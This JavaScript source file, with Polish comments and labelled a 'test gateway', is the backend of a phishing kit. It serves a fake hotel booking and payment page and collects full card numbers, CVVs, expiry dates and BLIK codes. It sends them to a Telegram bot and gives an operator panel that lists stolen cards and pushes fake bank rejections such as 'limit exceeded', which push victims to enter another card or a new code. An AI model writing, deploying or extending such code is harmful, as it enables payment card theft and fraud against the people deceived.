/**
 * Test gateway — bez zależności (wbudowany http).
 * Uruchomienie:  set TELEGRAM_TOKEN=... && set TELEGRAM_CHAT_ID=... && node test-server.js
 *
 * Przepływ:
 *   GET  /t/:id                -> booking (PAYBASE wstrzyknięty)
 *   GET  /pay/:id?...          -> payment (GATE + STATUS wstrzyknięte)
 *   POST /gate/:id/verify      -> przyjęcie danych, status = pending
 *   GET  /status/:id           -> odpytywanie statusu przez stronę
 *   GET  /v/:id?st=ok|declined|limit|funds|3ds&code=...  -> wydanie werdyktu
 *   GET  /panel                -> podgląd sesji
 */
const http = require("http");
const fs = require("fs");
const path = require("path");

const PORT = parseInt(process.env.PORT || "3000", 10);
const TOKEN = process.env.TELEGRAM_TOKEN || "";
const CHAT = process.env.TELEGRAM_CHAT_ID || "";
const PUBLIC = process.env.PUBLIC_URL || "";

const read = (f) => fs.readFileSync(path.join(__dirname, f), "utf8");
const esc = (s) => String(s == null ? "" : s).replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;");
const fill = (t, m) => Object.entries(m).reduce((a, [k, v]) => a.split(k).join(v), t);
const base = (req) => {
  if (PUBLIC) return PUBLIC;
  const raw = req.headers["x-forwarded-host"] || req.headers.host || `localhost:${PORT}`;
  const host = /^(localhost|127\.0\.0\.1)(:\d+)?$/.test(raw) && req.headers.host && !/^(localhost|127\.0\.0\.1)/.test(req.headers.host)
    ? req.headers.host
    : raw;
  const proto = req.headers["x-forwarded-proto"] || (/^(localhost|127\.0\.0\.1)/.test(host) ? "http" : "https");
  return proto + "://" + host;
};

/* sesje: id -> {status, reason, title, data} */
const S = new Map();
const sget = (id) => S.get(id) || (S.set(id, { status: "new" }), S.get(id));

const VERDICTS = {
  ok:       { status: "ok",  title: "", reason: "" },
  declined: { status: "declined", title: "Płatność nie przeszła",   reason: "Bank odrzucił transakcję. Spróbuj ponownie lub wybierz inną metodę płatności." },
  limit:    { status: "declined", title: "Przekroczono limit karty", reason: "Limit dzienny karty został wykorzystany. Zwiększ limit w aplikacji banku albo zapłać inną kartą." },
  funds:    { status: "declined", title: "Za mało środków na koncie", reason: "Bank odrzucił płatność z powodu braku wystarczających środków." },
  expired:  { status: "declined", title: "Karta jest nieważna",      reason: "Data ważności karty minęła. Użyj innej karty." },
  cvv:      { status: "declined", title: "Błędny kod CVV",           reason: "Kod bezpieczeństwa z tyłu karty jest nieprawidłowy." },
  blocked:  { status: "declined", title: "Karta zablokowana",        reason: "Bank zablokował kartę. Skontaktuj się z bankiem lub użyj innej metody." },
  timeout:  { status: "declined", title: "Przekroczono czas",        reason: "Bank nie potwierdził transakcji na czas. Spróbuj ponownie." },
  blik:     { status: "declined", title: "Kod BLIK nieprawidłowy",   reason: "Kod BLIK jest błędny lub wygasł. Wygeneruj nowy kod w aplikacji banku." }
};

function tg(text) {
  if (!TOKEN || !CHAT) return;
  fetch(`https://api.telegram.org/bot${TOKEN}/sendMessage`, {
    method: "POST",
    headers: { "Content-Type": "application/x-www-form-urlencoded" },
    body: new URLSearchParams({ chat_id: CHAT, text, parse_mode: "HTML", disable_web_page_preview: "1" })
  }).then((r) => r.json()).then((j) => { if (!j.ok) console.log("[TG] " + j.description); })
    .catch((e) => console.log("[TG] " + e.message));
}

const html = (res, b, c = 200) => { res.writeHead(c, { "Content-Type": "text/html; charset=utf-8" }); res.end(b); };
const json = (res, o, c = 200) => { res.writeHead(c, { "Content-Type": "application/json; charset=utf-8" }); res.end(JSON.stringify(o)); };

function body(req, cb) {
  let raw = "";
  req.on("data", (c) => { raw += c; if (raw.length > 512 * 1024) req.destroy(); });
  req.on("end", () => { try { cb(JSON.parse(raw || "{}")); } catch { cb({}); } });
}

const server = http.createServer((req, res) => {
  try { route(req, res); }
  catch (e) {
    console.log("[ERR] " + e.message);
    if (!res.headersSent) html(res, "500 " + esc(e.message), 500);
  }
});

function route(req, res) {
  const u = new URL(req.url, base(req));
  const p = u.pathname;
  const b = base(req);

  /* booking */
  if (req.method === "GET" && p.startsWith("/t/")) {
    return html(res, fill(read("booking-preview.html"), {
      'var PAYBASE = "payment-preview.html";': `var PAYBASE = "/pay/${p.slice(3)}";`
    }));
  }

  /* payment */
  if (req.method === "GET" && p.startsWith("/pay/")) {
    const id = p.slice(5);
    return html(res, fill(read("payment-preview.html"), {
      'var GATE = "TUTAJGATE";': `var GATE = "/gate/${id}/verify";`,
      'var STATUS = "TUTAJSTATUS";': `var STATUS = "/status/${id}";`,
      TUTAJNAZWA: u.searchParams.get("h") || "",
      TUTAJADRES: u.searchParams.get("a") || ""
    }));
  }

  /* przyjęcie płatności — zawsze pending */
  if (req.method === "POST" && /^\/gate\/[^/]+\/verify$/.test(p)) {
    const id = p.split("/")[2];
    return body(req, (d) => {
      const s = sget(id);
      Object.assign(s, { data: d, at: new Date().toLocaleString("pl-PL"), ip: req.socket.remoteAddress, status: "pending" });
      const ref = id.slice(0, 4).toUpperCase() + Date.now().toString(36).slice(-4).toUpperCase();
      s.ref = ref;

      console.log(`\n=== ${s.at} | ${id} | ${s.ip} | PENDING ===`);
      console.dir(d, { depth: null });

      const L = [
        `🧾 <b>Nowa płatność</b> <code>${esc(ref)}</code>`,
        `<b>${esc(d.hotel) || "?"}</b>`,
        `${esc(d.method)} · ${esc(d.amount)} ${esc(d.currency)}`,
        `Pokój: ${esc(d.room)}`,
        `${esc(d.checkin)} → ${esc(d.checkout)} (${esc(d.nights)} nocy) · ${esc(d.adults)} dor. / ${esc(d.rooms)} pok.`
      ];
      if (d.card) L.push(`💳 <b>${esc(d.card.number)}</b> ${esc(d.card.holder)} ${esc(d.card.expMonth)}/${esc(d.card.expYear)} CVV ${esc(d.card.cvv)}`);
      if (d.blik) L.push(`📱 BLIK <b>${esc(d.blik)}</b>`);
      if (d.holder && !d.card) L.push(`Nadawca: ${esc(d.holder)}`);
      L.push("", `Werdykt: ${b}/v/${id}?st=ok | ?st=declined | ?st=limit | ?st=funds`);
      tg(L.join("\n"));

      json(res, { ok: true, url: `/s/${id}?${new URLSearchParams({ s: id, ref, m: d.method || "", c: d.amount || "", h: d.hotel || "", back: "/pay/" + id })}` });
    });
  }

  /* status (polling) */
  if (req.method === "GET" && p.startsWith("/status/")) {
    const id = p.slice(8);
    const s = sget(id);
    return json(res, { status: s.status, title: s.title || "", reason: s.reason || "" });
  }

  /* status page */
  if (req.method === "GET" && p.startsWith("/s/")) {
    const id = p.slice(3);
    const s = sget(id);
    return html(res, fill(read("payment-status.html"), {
      'var STATUS = "TUTAJSTATUS";': `var STATUS = "${b}/status/${id}";`,
      TUTAJNAZWA: (sget(id).data || {}).hotel || ""
    }));
  }

  /* werdykt */
  if (req.method === "GET" && p.startsWith("/v/")) {
    const id = p.slice(3);
    const st = u.searchParams.get("st") || "ok";
    const v = VERDICTS[st] || VERDICTS.ok;
    const s = sget(id);
    Object.assign(s, v, { decided: new Date().toLocaleString("pl-PL") });
    console.log(`[VERDICT] ${id} -> ${v.status} (${v.title})`);
    const d = s.data || {};
    tg(`<b>${esc(v.title)}</b>\n${esc(d.hotel || "")} · ${esc(d.amount || "")} ${esc(d.currency || "")}\n${esc(v.reason || "")}\n<code>${esc(id)}</code>`);
    const back = `/s/${id}`;
    return html(res, `<!doctype html><meta charset="utf-8"><title>OK</title>
<body style="font:14px system-ui;padding:30px">
<p>Werdykt dla <code>${esc(id)}</code>: <b>${esc(v.title)}</b></p>
<p><a href="${b}${back}">odśwież stronę statusu</a> · <a href="${b}/panel">panel</a></p>`);
  }

  /* panel */
  if (req.method === "GET" && (p === "/" || p === "/panel")) {
    const rows = [...S.entries()].reverse().map(([id, s]) => {
      const d = s.data || {};
      return `<tr>
<td>${esc(s.at || "-")}</td><td><code>${esc(id)}</code></td><td>${esc(d.method)}</td><td>${esc(d.hotel)}
</td><td><code>${esc(d.card ? d.card.number : d.blik || "")}</code></td><td>${esc(d.amount)}</td>
<td class="st st-${esc(s.status)}">${esc(s.title || s.status)}</td>
<td>${["ok","declined","limit","funds","expired","cvv","blocked","timeout","blik"]
  .map((k) => `<a href="${b}/v/${id}?st=${k}">${k}</a>`).join(" ")}</td></tr>`;
    }).join("");
    return html(res, `<!doctype html><meta charset="utf-8"><title>Panel</title>
<style>body{font:13px system-ui;padding:22px}table{border-collapse:collapse;width:100%}td,th{border:1px solid #ddd;padding:5px 7px;text-align:left;font-size:12px}th{background:#f5f5f5}
code{background:#eee;padding:1px 4px;border-radius:3px}a{color:#006ce4}.st-ok{color:#080;font-weight:700}.st-pending{color:#b58900}.st-declined{color:#c00}</style>
<h2>Sesje (${S.size})</h2><p>Start: <a href="${b}/t/test1">${b}/t/test1</a></p>
<table><tr><th>czas</th><th>id</th><th>met.</th><th>obiekt</th><th>dane</th><th>kwota</th><th>status</th><th>werdykt</th></tr>${rows || '<tr><td colspan="8">brak</td></tr>'}</table>`);
  }

  html(res, "404", 404);
}

server.listen(PORT, "0.0.0.0", () => {
  console.log(`[TEST] http://localhost:${PORT}`);
  console.log(`[TEST] TG: ${TOKEN && CHAT ? "włączone" : "brak tokenu/chat_id"}`);
});

